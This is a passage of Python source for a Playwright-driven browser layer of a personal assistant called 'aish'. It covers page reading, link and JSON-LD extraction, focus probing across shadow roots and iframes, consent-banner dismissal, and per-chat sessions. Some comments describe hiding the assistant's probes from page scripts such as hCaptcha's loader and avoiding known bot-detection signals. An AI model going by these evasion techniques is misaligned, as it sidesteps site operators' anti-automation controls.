        state = await page.evaluate(_WATCH_JS)
    except Exception:  # noqa: BLE001 — a page that will not answer is not an error
        return None
    return state if isinstance(state, dict) else None


async def _body_text(page: Any) -> str:
    try:
        return await page.inner_text("body")
    except Exception:  # noqa: BLE001 — no body is a real answer: no text
        return ""


# Tiles must carry at least this share of the flat text's length, or the flat
# text stands. Tiling reads element-by-element, and a page drawn inside one
# closed shadow root would tile to almost nothing — handing that over as "the
# page" would silently shrink it, which no compression here is licensed to do.
SECTION_COVERAGE = 0.6


async def _sections(
    page: Any, flat_text: str, controls: list[browse_mod.Control] | None = None
) -> list[browse_mod.Section]:
    """The page as named tiles (#361 slice 2), or [] to keep the flat text —
    the floor is yesterday's behaviour, never less.

    The option-flood scrub is applied per tile with one fetch of the flood
    list, so a tiled page and a flat one hand the model the same scrubbed
    words and a section's content identity is the identity of what was
    SHOWN. Tiles come back MARKED (#364): each control is a sentinel at its
    position, which is why coverage is measured on the STRIPPED length — a
    3-char sentinel standing in for a long label must not shrink a tile below
    the floor and drop the whole page back to flat text."""
    if not flat_text:
        return []
    try:
        raw = await page.evaluate(
            browse_mod.SECTIONS_JS, {"max": browse_mod.SECTIONS_MAX, "mark": True}
        )
        floods = await page.evaluate(
            browse_mod.FLOOD_JS, {"inlineChoices": browse_mod.CHOICE_INLINE_MAX}
        )
    except Exception:  # noqa: BLE001 — a page that will not answer keeps its text
        return []
    tiles = [tile for tile in (raw or []) if isinstance(tile, dict)]
    for tile in tiles:
        tile["text"] = browse_mod.strip_option_floods(
            str(tile.get("text") or ""), list(floods or [])
        )
    sections = browse_mod.sections_from(tiles)
    tiled = sum(
        len(browse_mod.strip_controls(section.text, controls or []))
        for section in sections
    )
    if tiled < SECTION_COVERAGE * len(flat_text):
        return []
    return sections


async def _without_option_floods(page: Any, text: str) -> str:
    """The page text with long dropdowns collapsed to a count.

    Applied to what is HANDED OVER and never to what a judgement is made on:
    `is_challenge` and the thin-page test were measured on whole bodies, and a
    page that shrinks by 3 500 characters here would cross both."""
    if not text:
        return text
    try:
        floods = await page.evaluate(
            browse_mod.FLOOD_JS, {"inlineChoices": browse_mod.CHOICE_INLINE_MAX}
        )
    except Exception:  # noqa: BLE001 — a page that will not answer keeps its text
        return text
    return browse_mod.strip_option_floods(text, list(floods or []))


async def _password_field_state(page: Any) -> bool | None:
    """Does the RENDERED page show a password box? True, False, or **None for
    could-not-tell**.

    Playwright's selector engine pierces open shadow roots, so this sees a form
    the serialized HTML does not — the same reason `Page.text` is taken from the
    DOM and not from `page.content()`.

    `query_selector` raises on a page that is navigating or closing under it,
    which a settled-then-acting flow does produce, and *raised* is not *no*.

    It had two consumers with opposite defaults; since #320 the evidence
    capture no longer asks, so `_has_password_field` is the only one left. The
    third value stays because the resolution is a DECISION and has to be
    visible as one: telling the model a page is a wall when aish could not tell
    would be a false claim about his account, so the unknown is resolved to
    `False` there — explicitly, at the one line that does it, rather than by an
    `except` that happens to return the same thing.
    """
    try:
        return (await page.query_selector("input[type=password]")) is not None
    except Exception:  # noqa: BLE001 — see the docstring: this is not False
        return None


async def _has_password_field(page: Any) -> bool:
    """Is the RENDERED page showing a password box, as the MODEL is told it?

    Unchanged behaviour, stated deliberately: a page that will not answer is
    not a wall. Refusing to call something a sign-in page when aish could not
    tell is the safe direction for everything the model and the owner are told.
    This is the ONE line that resolves the unknown, and it is written as
    `is True` rather than as truthiness so the resolution cannot drift.
    """
    return await _password_field_state(page) is True


async def _visible_password_boxes(page: Any) -> int:
    """How many password boxes the replay would see. A page that will not
    answer counts 0, which spends no sign-in: the safe direction here is to
    not type a password where aish could not look."""
    try:
        return int(await page.evaluate(VISIBLE_PASSWORDS_JS) or 0)
    except Exception:  # noqa: BLE001 — could-not-tell is not one box
        return 0


# The page's own <main>, when it declares one. Purely a BUDGET decision: a read
# is capped at DOCS_MAX_CHARS, and on a shop the leading kilobytes are category
# navigation — so the cap fell inside the chrome and cut the offers short.
# Measured on the allegro.pl listing this was built for: body 13 473 chars,
# <main> 10 966, and within the SAME cap that is 25 linked offers instead of 15.
#
# It is applied only to what is handed back, never to what `is_challenge`
# judges. Narrowing the text a wall is detected in would move thresholds this
# module measured on whole bodies, and a page wrongly called a wall is the
# expensive failure here (see the reasoning around CHALLENGE_MAX_CHARS).
_MAIN_JS = """() => {
  const m = document.querySelector('main, [role="main"]');
  return m ? m.innerText : '';
}"""

# A <main> that holds most of the page is the page; one that holds a fragment
# means the site puts its content elsewhere, and preferring it would silently
# DROP content. Half is the line: losing text costs more than keeping chrome.
_MAIN_MIN_SHARE = 0.5


async def _main_text(page: Any, body: str) -> str:
    """`body` narrowed to <main>, or "" when that would lose content."""
    try:
        main = (await page.evaluate(_MAIN_JS)) or ""
    except Exception:  # noqa: BLE001 — no <main> is the common case, not a fault
        return ""
    return main if len(main) >= _MAIN_MIN_SHARE * len(body) else ""


# Anchors, with the text they are ON. A rendered page had its hrefs thrown
# away — fine for an article, fatal for a shop, where the URL IS the answer.
# Without it the model could see that an offer costs 34,99 zł and had no way to
# say where it was, so it fell back to web_search'ing `site:allegro.pl` for the
# URL of a title it had already read — 66 times in one session, against a system
# prompt that forbids exactly that. An instruction loses to a missing capability.
#
# `innerText`, not `textContent`: it is what the reader SEES, so a hidden menu
# does not enter the text, and it matches `inner_text('body')` line for line —
# which is what lets the merge attach each URL to its own line rather than
# handing over a separate list the model would have to join by title (the
# error-prone step this whole fix removes).
#
# Shadow roots are walked because `querySelectorAll` does not pierce them and a
# site that renders its cards into one would otherwise look link-free. Site
# chrome is excluded: on the measured listing that is ~30 anchors of category
# navigation, spent inside a budget the offers need.
_LINK_CHROME = 'nav, header, footer, [role="navigation"], [role="banner"], [role="contentinfo"]'
_LINKS_MAX = 150
_LINKS_JS = """(chrome) => {
  const out = [];
  const walk = (root) => {
    for (const el of root.querySelectorAll('*')) {
      if (el.shadowRoot) walk(el.shadowRoot);
      if (el.tagName !== 'A' || !el.getAttribute('href')) continue;
      if (el.closest && el.closest(chrome)) continue;
      const href = el.href || '';
      if (!/^https?:/i.test(href)) continue;
      const text = (el.innerText || '').trim();
      if (!text) continue;   // an image-only anchor duplicates its title anchor
      out.push([text.split('\\n')[0].trim(), href]);
    }
  };
  walk(document);
  return out;
}"""


async def _content_links(page: Any) -> list[tuple[str, str]]:
    try:
        found = await page.evaluate(_LINKS_JS, _LINK_CHROME)
    except Exception:  # noqa: BLE001 — no links is a fine answer: a page of text
        return []
    return [(str(t), str(h)) for t, h in found][:_LINKS_MAX]


async def _declared_images_async(page: Any) -> list[str]:
    try:
        return list(await page.evaluate(_IMAGES_JS))[:3]
    except Exception:  # noqa: BLE001 — no images is a fine answer
        return []


# What the page DECLARES about itself, for Google and every other indexer:
# schema.org in JSON-LD. Almost every commercial page on the web carries it,
# because rich results require it — which makes it the one description of a page
# that is language-independent, layout-independent, and not a guess.
#
# It lives in a <script>, so `inner_text` cannot see it and never could: the
# reader takes what a PERSON sees, and this is the half written for machines.
# That blindness is why a price could only ever be inferred from position on the
# page, which is what put a neighbouring advert's figure in an answer.
#
# The raw strings are handed back and interpreted in Python. A page can declare
# a 500 KB @graph, so the read is capped HERE, at the point where the size is
# known and before any of it is carried anywhere.
_LD_JSON_MAX = 60_000
_LD_JSON_BLOCKS = 8
_LD_JSON = """(max) => {
  const out = [];
  for (const el of document.querySelectorAll('script[type="application/ld+json"]')) {
    const raw = (el.textContent || '').trim();
    if (raw && raw.length <= max) out.push(raw);
    if (out.length >= 8) break;
  }
  return out;
}"""


async def _declared_data_async(page: Any) -> list[str]:
    try:
        blocks = list(await page.evaluate(_LD_JSON, _LD_JSON_MAX))
    except Exception:  # noqa: BLE001 — a page that declares nothing is normal
        return []
    return blocks[:_LD_JSON_BLOCKS]


# What the page currently has focused, so the phone can show WHICH field it is
# and offer a proper editor for it.
#
# A password's value is NEVER read back. The frame shows dots, so the pixels
# have never carried it — reading `input[type=password].value` would be
# strictly NEW exposure, and the value may be one Chrome's own profile
# autofilled, i.e. a stored credential aish never saw typed. Rendering it
# masked on the phone does not undo transmitting it. Refusal keys on
# autocomplete too, because sites flip type=password to type=text for their own
# reveal button and tapping that first would otherwise launder the value.
# What REALLY has focus, across shadow boundaries.
#
# `document.activeElement` stops at the shadow HOST: focus a field inside an
# open shadow root and the document reports the custom element wrapping it, at
# every level above it. Measured on qatarairways.com, whose booking widget is
# an Angular app inside `<app-nbx-explore>` — focusing the destination box
# leaves `document.activeElement` as APP-NBX-EXPLORE while the shadow root's
# own `activeElement` is the input, focused, ready to type.
#
# Both halves of aish that ask "what has focus" got the wrapper. `_focus`
# concluded focus had not landed and threw away the KEYBOARD rung of the press
# ladder — the rung that exists for exactly the control a real click cannot
# reach — so a field aish had successfully focused was reported as "would not
# take the action, by click, by keyboard, or otherwise" (#273). The owner's
# view asked the same question to decide whether to offer a keyboard, and a
# custom element is not editable, so it offered none.
_DEEP_ACTIVE_JS = """
  const deepActive = () => {
    let node = document.activeElement;
    while (node && node.shadowRoot && node.shadowRoot.activeElement) {
      node = node.shadowRoot.activeElement;
    }
    return node;
  };
"""

_FOCUS_JS = """() => {""" + _DEEP_ACTIVE_JS + """
  const a = deepActive();
  if (!a || a === document.body || a === document.documentElement) return null;
  const tag = a.tagName.toLowerCase();
  const type = (a.getAttribute('type') || 'text').toLowerCase();
  const auto = (a.getAttribute('autocomplete') || '').toLowerCase();
  // date/time inputs open Chrome's NATIVE picker, which screenshots cannot
  // capture — but they accept typed text, so they are treated as editable and
  // the owner types the value rather than facing an invisible calendar.
  const TEXTLIKE = ['text','search','email','url','tel','number','password','',
                    'date','datetime-local','month','week','time'];
  const secret = type === 'password' ||
                 auto === 'current-password' || auto === 'new-password';
  const editable = tag === 'textarea' || a.isContentEditable ||
                   (tag === 'input' && TEXTLIKE.includes(type));
  // trimmed: a blank-but-present aria-label (booksy's is " ") must not win
  // over the visible <label>, or the editor opens with no name on it.
  let label = (a.getAttribute('aria-label') || '').trim() ||
              (a.getAttribute('placeholder') || '').trim();
  if (!label && a.id) {
    try {
      const l = document.querySelector('label[for="' + CSS.escape(a.id) + '"]');
      if (l) label = l.innerText.trim();
    } catch (e) { /* an id CSS.escape cannot handle is simply unlabelled */ }
  }
  if (!label) label = a.getAttribute('name') || '';
  // A <select> opens native UI too, so its options are sent up and the phone
  // draws its own picker.
  let options = null;
  if (tag === 'select') {
    options = [...a.options].slice(0, 200).map(o => ({
      value: o.value, label: (o.label || o.text || o.value).slice(0, 80),
      chosen: o.selected,
    }));
  }
  const r = a.getBoundingClientRect();
  // value ONLY for a real field, and never for a secret. Falling back to
  // innerText here would ship the whole page as a "field value".
  const value = (editable && !secret && typeof a.value === 'string') ? a.value : '';
  return {
    tag, type, options,
    kind: secret ? 'password' : (editable ? 'text' : (tag === 'select' ? 'select' : 'other')),
    editable, secret, label: label.slice(0, 80),
    value: value.slice(0, 4000),
    rect: { x: r.x, y: r.y, w: r.width, h: r.height },
  };
}"""


async def _view_eval(owner: Any, page: Any, js: str, *, quiet: bool = True) -> Any:
    """Run one of aish's own probes on the view's top page WITHOUT the page
    seeing it: in an isolated world, which shares the DOM and nothing else.

    `page.evaluate` runs in the page's own JavaScript, so the watcher's global
    and its observers were there for any script on the page to find — and on
    booksy.com that includes hCaptcha's loader, in the one tab hCaptcha treated
    differently. Measured: Chrome hands back the SAME isolated world for the
    same document on every call (the watcher's counters persist), the world
    reads the page's DOM, and the page's `window` never sees what it defines.

    No fallback into the page: a probe that cannot run here returns None, which
    every caller already reads as could-not-tell. With `quiet=False` the
    failure is raised instead, for callers that skip on an exception."""
    try:
        session = getattr(owner, "view_webauthn", None)
        if session is None:
            session = await page.context.new_cdp_session(page)
            owner.view_webauthn = session
        tree = await session.send("Page.getFrameTree")
        world = await session.send(
            "Page.createIsolatedWorld",
            {"frameId": tree["frameTree"]["frame"]["id"], "worldName": "aish"},
        )
        answer = await session.send(
            "Runtime.evaluate",
            {
                "expression": f"({js})()",
                "contextId": world["executionContextId"],
                "returnByValue": True,
                "awaitPromise": True,
            },
        )
        if "exceptionDetails" in answer:
            raise RuntimeError("probe threw")
        return answer.get("result", {}).get("value")
    except Exception:
        if not quiet:
            raise
        return None


async def _focus_info(
    page: Any, click: tuple[float, float] | None, main_eval: Any = None
) -> dict | None:
    """The focused field, in FRAME coordinates, or None.

    Probes child frames too — a login form is routinely in an iframe — and
    offsets their rects by the iframe's own box so the client can outline it in
    the one coordinate space it knows."""
    # A frame whose focused element is an <iframe> has handed focus DOWN to it:
    # the field is in the child. Measured on booksy.com, whose sign-in is a
    # cross-origin iframe — the main document answered "an iframe, not
    # editable" first, the child frame holding the focused e-mail input was
    # never asked, and tapping the field offered no keyboard. The iframe stays
    # as the answer only when no frame below it can say more.
    delegated: dict | None = None
    for frame in page.frames:
        try:
            if frame is page.main_frame and main_eval is not None:
                info = await main_eval(_FOCUS_JS)
            else:
                info = await frame.evaluate(_FOCUS_JS)
        except Exception:  # noqa: BLE001 — a cross-origin or dead frame is simply skipped
            continue
        if not info:
            continue
        if info["tag"] in ("iframe", "frame"):
            delegated = delegated or info
            continue
        if frame is not page.main_frame:
            try:
                element = await frame.frame_element()
                box = await element.bounding_box()
                if box:
                    info["rect"]["x"] += box["x"]
                    info["rect"]["y"] += box["y"]
            except Exception:  # noqa: BLE001 — un-offsettable: outline would lie, so drop it
                info["rect"] = {"x": 0, "y": 0, "w": 0, "h": 0}
        # Did the tap land ON this field? Focus also moves as a SIDE EFFECT —
        # pages autofocus their first input, and dismissing a cookie banner can
        # leave focus in one. Opening an editor then is the "surprising popup"
        # complaint rebuilt, so the client only opens one when the owner
        # actually aimed at the field.
        return _mark_tapped(info, click)
    return _mark_tapped(delegated, click) if delegated else None


def _mark_tapped(info: dict, click: tuple[float, float] | None) -> dict:
    r = info["rect"]
    info["tapped"] = bool(
        click
        and r["w"]
        and r["x"] <= click[0] <= r["x"] + r["w"]
        and r["y"] <= click[1] <= r["y"] + r["h"]
    )
    return info


async def _dismiss_consent(page: Any) -> str:
    """Take a consent wall down with the word list. The selector that matched,
    or "".

    It used to return `None`, swallow every exception, and be called from six
    places, which meant a banner it failed to dismiss was invisible at all six
    (#322). The return value is what lets a caller say so.

    **It does NOT count itself, and that is the whole design of the counter.**
    Five of the six callers run this speculatively on a page that has just
    opened, where no banner is the overwhelmingly common case — count there and
    "missed" is ~100% forever and says nothing about whether the list works.
    The tally is noted by `_uncover` instead, which asks only when the
    structural check has ALREADY found something on top of a control: *the list
    was handed a known obstruction, and this is whether it cleared it.* That
    number going to zero is a list that has stopped matching.

    Still best-effort by design: a page with no banner is the norm and must
    cost nothing but the probes."""
    for selector in _CONSENT_SELECTORS:
        try:
            button = page.locator(selector).first
            if await button.is_visible(timeout=800):
                await button.click(timeout=2_000)
                await page.wait_for_timeout(1_200)
                return selector
        except Exception:  # noqa: BLE001 — best effort; a missing banner is the norm
            continue
    return ""


def _watch_console(page: Any, log: Any) -> None:
    """Record what THIS page writes to its own console.

    Two Playwright events, because they are two different things and the one
    that matters most here is the second: `console` is the page calling
    `console.error`/`warn`, and `pageerror` is a handler THROWING, which writes
    nothing to `console` at all. A login button whose handler died on
    `ReferenceError: grecaptcha is not defined` produces only the second, and
    that is precisely the sentence a day of guessing at eon.pl did not have.

    Attached per PAGE and never per session, because a session's page is
    replaced when a control opens a new tab (`_adopt_new_tab`) — handlers on
    the old document would go on reporting a page nobody is driving.

    Every handler is total: it runs on the owner loop from Playwright's own
    dispatch, where a raised exception is one nothing is waiting for, and a
    console message is an extra that must never cost the action it describes.
    Attaching is suppressed for the same reason the capture is — a page object
    that has no `on` is a page that gets no console, never a failed browse."""

    def field(msg: Any, name: str) -> str:
        # `type` and `text` are PROPERTIES in Playwright's Python API and
        # METHODS in its JavaScript one. Reading them either way costs one
        # `callable` check and removes a whole class of silent failure: a
        # bound method stringifies to something no level matches, so the
        # message would be dropped with nothing anywhere saying why.
        value = getattr(msg, name, "")
        return str((value() if callable(value) else value) or "")

    def message(msg: Any) -> None:
        with contextlib.suppress(Exception):
            target = log() if callable(log) else log
            if target is not None:
                target.note(field(msg, "type"), field(msg, "text"))

    def threw(exc: Any) -> None:
        with contextlib.suppress(Exception):
            target = log() if callable(log) else log
            if target is not None:
                target.note(browse_mod.CONSOLE_UNCAUGHT, str(exc))

    with contextlib.suppress(Exception):
        page.on("console", message)
        page.on("pageerror", threw)


def _watch_traffic(page: Any, session: Any) -> None:
    """Count this page's outstanding requests onto `session` (#348).

    The same three events `_Owner.view_requests` uses, for the same reason and
    with the same clamp: `requestfailed` and `requestfinished` do not both fire
    for every request on every engine, and a counter that can go negative would
    read as "nothing outstanding" at exactly the wrong moment.

    Never raises. A page that will not accept listeners leaves the count at
    zero, which degrades to the behaviour that existed before this — waiting on
    the quiet clock alone — rather than to a wait that never ends."""

    # Bound to THIS page. `_adopt_new_tab` leaves the old tab open and its
    # listeners attached, so without this an SSE stream or a long-poll on a
    # tab the session has walked away from would keep incrementing the count
    # for the page it moved TO — and every settle there would pay the full
    # grace, forever. `adopt` resets the number; this stops the old page
    # writing to it at all.
    def mine() -> bool:
        return getattr(session, "page", None) is page

    def started(_req: Any) -> None:
        if mine():
            session.inflight += 1

    def ended(_req: Any) -> None:
        if mine():
            session.inflight = max(0, session.inflight - 1)

    with contextlib.suppress(Exception):
        page.on("request", started)
        page.on("requestfinished", ended)
        page.on("requestfailed", ended)


class _Session:
    """ONE CHAT's browse page, and what is true about it.

    `epoch` counts documents THIS session has driven — it is what a chat
    carries between calls so an act cannot land on a page that changed under
    it (#272). Per-session rather than per-owner now that every chat has its
    own page: a counter shared across chats would make every other chat's act
    look like a page change to this one.

    `inflight` is how many requests this page has out RIGHT NOW (#348). The
    view page has had this since #223 (`_Owner.view_requests`); the model's
    page never did, so `_settle` could let go after five quiet seconds with a
    request the act itself provoked still on the wire. It is used in ONE
    direction only — to keep waiting, never to stop sooner. See `_settle`."""

    def __init__(self, page: Any) -> None:
        # What the page said while the action now running was carried out.
        # It belongs to the SESSION and not to the page, because the page is
        # replaced mid-act when a control opens a tab and the messages either
        # side of that are one action's evidence.
        self.console = browse_mod.ConsoleLog()
        self.inflight = 0
        self.adopt(page)
        self.epoch = 0
        self.handoff_resumed_epoch: int | None = None
        self.paused_for_view = False
        self.paused_at = 0.0
        self.pause_reason = ""
        self.saved_viewport: dict | None = None
        self.view_listeners_attached = False
        # The reference nonce is minted PER RENDER now (see the snapshot
        # assembly), not once per session: a reference must name which render it
        # came from, and the cross-render lifetime it used to carry lives in the
        # per-chat ledger instead. Nothing stamps a session-wide nonce here.
        self.touched = time.monotonic()

    def adopt(self, page: Any) -> None:
        """Drive `page` from now on, listening to its console and its traffic.

        The ONE place a session's page is assigned, so a tab this session moves
        to cannot be one whose console nobody is recording.

        The in-flight count is reset rather than carried: requests belonging to
        the page being left will never report finishing on the page being
        joined, and a count that only ever goes up is a wait that never ends."""
        self.page = page
        self.inflight = 0
        _watch_console(page, self.console)
        _watch_traffic(page, self)

    def live(self, now: float) -> bool:
        if self.paused_for_view:
            if self.paused_at and now - self.paused_at > VIEW_MAX_IDLE:
                self.paused_for_view = False
                self.pause_reason = ""
                return False
            try:
                return not self.page.is_closed()
            except Exception:  # noqa: BLE001
                return False
        if now - self.touched > BROWSE_MAX_IDLE:
            return False
        try:
            return not self.page.is_closed()
        except Exception:  # noqa: BLE001 — a page that cannot answer is gone
            return False


class _Owner:
    """The one thread that touches Playwright — and now an event LOOP, not a
    job queue.

    It was a queue, and that quietly cost aish a property it has everywhere
    else: `_execute_tool_calls` fans read-only tools out concurrently because
    they are network-bound, so a turn reading three pages should take as long
    as the slowest. Routed through one serial browser they took the SUM —
    measured live at 7.0s, 11.5s, 14.3s for three Allegro pages, and the third
    was slow enough that a half-painted page got mistaken for a block wall.

    The fix is not more browsers. Chrome locks the profile, and the profile is
    the point: one set of the owner's sessions, shared by every read. So it is
    one browser with many TABS, driven by the async API on a loop this thread
    owns — `read()` still blocks its caller, but N callers now overlap inside
    one Chrome.
    """

    def __init__(self) -> None:
        self._playwright: Any = None
        self._context: Any = None
        # The SEARCH browser: a second Chrome on `search_profile_dir()`, signed
        # into nothing. Held beside the owner's rather than replacing it because
        # the two answer different questions — one reads the web AS HIM, this
        # one reads it as nobody — and a single context could only ever be one
        # of those at a time.
        self._cold: Any = None
        self.loop: Any = None
        self._ready = threading.Event()
        self._lock: Any = None  # created on the loop: guards context setup
        # The page a remote view is driving, when one is open. Held here
        # because it must outlive a single job: the whole point of the view is
        # that tap, type and tap again land on the SAME page.
        self.view: Any = None
        # Browse chat key whose tab was handed over to `self.view` for
        # interactive 2FA/CAPTCHA solving without destroying the session.
        self.view_handoff_key: str = ""
        # Which profile the view is driving. Outlives the view itself: the
        # owner confirms a sign-in AFTER closing it, and that confirmation has
        # to land in the right record.
        self.view_cold = False
        self.recorded_nav = -1
        self.view_hosts: set[str] = set()
        self.view_touched = 0.0
        self.busy = 0
        # When a job last FINISHED on this browser. `busy` only answers "is one
        # running right now", which made the reaper reap a context that had been
        # used seconds earlier and charge the next read a ~2s relaunch (#224).
        # 0.0 means nothing has ever run: reaping a context that was never
        # opened is a no-op, so the eager value is the right one.
        self.last_used = 0.0
        self.notice = ""   # something native happened that the frame cannot show
        # Counts documents, not URLs. A logout that lands back on a similar
        # address, an SPA route change, or a plain reload all replace the
        # document without necessarily changing `url` — and the owner watched
        # his zoom survive a Google logout because of exactly that.
        self.navigations = 0
        self.pending_signin = ""   # host a password was submitted to
        # What the owner is part-way through typing into a login form, held so
        # it can be SAVED if the sign-in works (#280). Never written anywhere
        # until then, dropped when the view ends, and never logged or traced —
        # the remote-view input path retains nothing by default and this is the
        # one bounded exception, opened only by his own checkbox.
        self.pending_credential: dict = {}
        # The view page a credential watcher is attached to, so it is attached
        # once per view rather than once per keystroke (#296).
        self.credential_watch: Any = None
        # Hosts whose page ASKED FOR A PASSWORD while he was looking at it.
        # This — not the browsing history — is what `view_close` may ask him
        # about. See `_note_visit`.
        self.password_hosts: set[str] = set()
        # Hosts this view WATCHED a sign-in complete at. Recorded, not asked.
        self.signed_in_here: set[str] = set()
        self.pending_nav = -1      # the navigation count when that happened
        self.last_url = ""         # where the view was, so it can be reopened
        # How many requests the VIEW page has in flight (#223). Counted from
        # Playwright's own request events rather than from anything injected
        # into the page: wrapping `window.fetch` would answer the same question
        # and would also make `fetch.toString()` report non-native code, which
        # is a bot-detection signal on exactly the sites this browser exists to
        # read. It only ever DECIDES TO SKIP work, so every way of being wrong
        # about it — a leaked count, a long-poll that never finishes — leaves
        # the number too high and the behaviour exactly as it was.
        self.view_requests = 0
        # What the site REFUSED on the view page, for his eyes only (see
        # `failure_report`): the most recent few for the life of the view,
        # sent with EVERY frame rather than drained into one, so a frame that
        # is never sent cannot take a report down with it.
        self.view_failures: list[dict] = []
        self.view_failures_pending = 0   # replies still being read
        # Every spelling of every password typed into this view, for the life
        # of the view. Kept apart from `pending_credential`, which is cleared
        # the moment a sign-in looks done — an interstitial looks done too.
        self.view_secret_needles: list[str] = []
        self.view_console = ViewConsole()
        # How the view's passkey dialogs are kept away (`_no_native_passkey_ui`)
        # and the CDP session that does it, held so it is not detached.
        self.view_passkeys = ""
        self.view_webauthn: Any = None
        # The pages the MODEL is driving (#237, #272), ONE PER CHAT. Each is a
        # page on the same context, never the view's: the view is the owner's
        # hands at a phone viewport, and the two must not fight over one page.
        # Held on the owner because a browse session is exactly the thing that
        # has to outlive a single job — click, read, click again, all on the
        # same document.
        #
        # Keyed by chat, and that is the whole of #272's second half. One slot
        # meant a second chat's `browse(url)` did not open its own page, it
        # NAVIGATED the page the first chat was standing on — measured on
        # 2026-08-22, where a chat searching for flights spent 225 seconds
        # typing into another chat's IMDb ratings page. A tab costs memory; a
        # chat silently driving another chat's session costs the owner's
        # account.
        self.browse_pages: dict[str, _Session] = {}
        # Downloads that arrived, as (page, download). Stashed by a SYNC event
        # handler and saved afterwards inside the job: registering an async
        # handler would need its own task, and wrapping every click in
        # `expect_download` would make every ordinary click pay that timeout.
        #
        # Keyed by PAGE because the tab that downloads is very often not the tab
        # that was clicked: a `target=_blank` download link opens a fresh tab
        # which Chrome closes the instant the transfer starts. Listening on the
        # one tab aish opened missed every invoice on eon.pl — the file arrived
        # in a tab nobody was listening to, and the snapshot faithfully reported
        # that nothing had happened (#246). So the listener goes on the CONTEXT,
        # and who a download belongs to is decided here instead.
        self.downloads: list[tuple[Any, Any]] = []
        # Pages a `read` owns. Everything else on the context is the browse
        # session's — including a popup that lived for half a second.
        self.read_pages: set[Any] = set()

    def watch_downloads(self, page: Any) -> None:
        """Record what this page downloads. Registered for EVERY page."""
        page.on("download", lambda download: self.downloads.append((page, download)))

    def claimable(self, page: Any, *, browse_page: Any) -> bool:
        """Whether `browse_page`'s chat may take `page` as its own.

        A page a `read` opened belongs to the read, which CLOSES it on its way
        out; a page another chat is standing on belongs to that chat. Anything
        else on the context is this session's — including the popup that lived
        for half a second.

        Asked in one place because both callers ask it about the same set and a
        second phrasing is what produced #291: a new tab was adopted with no
        exclusion at all, so a read landing inside a press window moved the
        chat onto the reader's tab and the read then closed it."""
        if page is browse_page:
            return True
        others = {
            session.page
            for session in self.browse_pages.values()
            if session.page is not browse_page
        }
        return page not in self.read_pages and page not in others

    def take_downloads(
        self, *, read_page: Any = None, browse_page: Any = None
    ) -> list[Any]:
        """Drain the downloads belonging to one caller.

        A read takes its own page's. A browse session takes its own page's plus
        anything belonging to no read and to no OTHER chat — which is what
        keeps the ephemeral popup counting (the `target=_blank` download tab
        Chrome closes the instant the transfer starts) without handing it to
        whichever chat happened to snapshot next."""
        keep: list[tuple[Any, Any]] = []
        mine: list[Any] = []
        for page, download in self.downloads:
            if read_page is not None:
                claim = page is read_page
            else:
                claim = self.claimable(page, browse_page=browse_page)
            (mine if claim else keep).append(download if claim else (page, download))
        self.downloads = keep
        return mine

    def run(self) -> None:

        self.loop = asyncio.new_event_loop()
        asyncio.set_event_loop(self.loop)
        self._lock = asyncio.Lock()
        self._ready.set()
        self.loop.create_task(self._reap())
        self.loop.run_forever()

    async def _reap(self) -> None:
        """Close an idle browser. Same rules as the queue version: never reap a
        live view (a 2FA pause outlasts any sane idle timer), never let an
        abandoned one hold Chrome forever, and never reap mid-read."""

        while True:
            await asyncio.sleep(IDLE_SECONDS)
            if self.reapable(time.monotonic()):
                await self._close()

    def reapable(self, now: float) -> bool:
        """May the browser be closed at `now`? A pure decision, so the rule can
        be tested without a timer or a Chrome.

        Three reasons to keep it, and the third was missing (#224). A job is
        RUNNING (`busy`). Somebody is part-way through something that outlives
        one job (`held`). Or a job merely FINISHED RECENTLY — which the tick
        alone could not see, because it fired on a wall-clock cadence rather
        than on how long the browser had actually been quiet. A read that
        landed five seconds before the tick met a closed context and paid the
        ~2s relaunch, and on a busy chat that repeats every three minutes.

        The idle window is therefore between one and two ticks, deliberately.
        Sampling more often to tighten it would spend wakeups to reclaim memory
        a few seconds sooner, and the launch it saves is worth more than the
        seconds of Chrome it keeps."""
        if self.busy or self.held():
            return False
        return now - self.last_used >= IDLE_SECONDS

    def held(self) -> bool:
        """Is somebody part-way through something? Then this browser stays.

        Two flows outlive a single job and both die if the context goes: the
        owner's own window, and the model's browse session. Each gets a ceiling
        so an abandoned one cannot hold Chrome forever — this box runs a Home
        Assistant VM and Colima under a 16 GB roof, and an idle Chrome is not
        free."""
        now = time.monotonic()
        if self.view is not None and now - self.view_touched <= VIEW_MAX_IDLE:
            return True
        return any(
            session.live(now) for session in list(self.browse_pages.values())
        )

    async def _open(
        self,
        profile: Path,
        *,
        args: list[str] | None = None,
        viewport: dict | None = None,
        device_scale_factor: float | None = None,
    ) -> Any:
        """Launch one persistent context on `profile`. Caller holds the lock."""
        if profile == profile_dir() and (why := screen_holds_profile()):
            raise BrowserUnavailable(why)
        try:
            from playwright.async_api import async_playwright
        except ImportError as exc:  # pragma: no cover — see unavailable_reason
            raise BrowserUnavailable(str(exc)) from exc
        if self._playwright is None:
            self._playwright = await async_playwright().start()

        async def launch():
            paths.ensure_private_dir(profile)
            return await _launch(
                self._playwright,
                args=args or _OFFSCREEN_ARGS,
                profile=profile,
                viewport=viewport,
                device_scale_factor=device_scale_factor,
            )

        try:
            context = await launch()
        except Exception as exc:  # noqa: BLE001 — specific, recoverable causes
            # Two recoverable ways a launch dies, each retried ONCE:
            #
            # 1. Chrome leaves a SingletonLock in the profile when it dies badly.
            #    Every later launch then fails until somebody kills Chrome by
            #    hand — on a headless server with nobody in front of it.
            # 2. The Playwright DRIVER process is gone (killed under memory
            #    pressure, crashed). `self._playwright` is then a corpse and
            #    every later launch on it fails identically, so the browser
            #    stays dead for the life of this thread — the whole service —
            #    which is what one driver death did for hours
            #    (session-20260909-132410). Restart the driver and try again.
            if _clear_stale_lock(exc, profile):
                context = await launch()
            elif _driver_is_dead(exc):
                await self._restart_driver()
                context = await launch()
            else:
                raise
        # On the CONTEXT, so a tab aish never opened still reports what it
        # downloaded — see `_Owner.downloads`.
        context.on("page", self.watch_downloads)
        for page in list(context.pages):
            self.watch_downloads(page)
        return context

    async def _restart_driver(self) -> None:
        """Drop a dead Playwright driver and start a fresh one.

        The cached handles that depended on the old driver are gone with it, so
        they are cleared too — a `_context`/`_cold` pointing at a dead driver
        would fail the same way the launch just did. The next `context()` /
        `cold_context()` relaunches from scratch."""
        old = self._playwright
        self._playwright = None
        self._context = None
        self._cold = None
        if old is not None:
            with contextlib.suppress(Exception):
                await old.stop()
        from playwright.async_api import async_playwright

        self._playwright = await async_playwright().start()

    async def context(
        self,
        *,
        args: list[str] | None = None,
        viewport: dict | None = None,
        device_scale_factor: float | None = None,
    ) -> Any:
